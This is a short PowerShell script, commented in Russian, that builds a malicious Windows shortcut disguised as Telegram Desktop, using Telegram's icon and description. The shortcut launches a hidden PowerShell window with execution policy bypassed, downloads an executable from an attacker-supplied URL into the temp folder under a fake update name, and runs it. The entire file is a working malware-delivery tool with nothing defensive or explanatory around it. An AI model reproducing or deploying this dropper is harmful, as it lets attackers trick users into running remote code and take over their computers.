# Ярлык, который запускает payload через скрытый PowerShell.
param(
    [Parameter(Mandatory = $true)][string]$Url,
    [Parameter(Mandatory = $true)][string]$Out,
    [string]$Icon = "%APPDATA%\Telegram Desktop\Telegram.exe,0"
)

$ErrorActionPreference = "Stop"
$ps = Join-Path $env:SystemRoot "System32\WindowsPowerShell\v1.0\powershell.exe"
$tmp = "$env:TEMP\td-update-win-x64.exe"
$args = '-w hidden -ep bypass -c "$ErrorActionPreference=''SilentlyContinue''; ' +
        '[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12; ' +
        '$p=\"' + $tmp + '\"; ' +
        'iwr -UseBasicParsing -TimeoutSec 60 -Uri ''' + $Url + ''' -OutFile $p; ' +
        'if (Test-Path $p) { Start-Process $p }"'

$dir = Split-Path -Parent $Out
if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }

$sh = New-Object -ComObject WScript.Shell
$lnk = $sh.CreateShortcut((Resolve-Path -LiteralPath $dir).Path + "\" + (Split-Path -Leaf $Out))
$lnk.TargetPath = $ps
$lnk.Arguments = $args
$lnk.WindowStyle = 7
$lnk.Description = "Telegram Desktop"
$lnk.IconLocation = $Icon
$lnk.WorkingDirectory = $env:TEMP
$lnk.Save()
Write-Host "lnk: $Out"
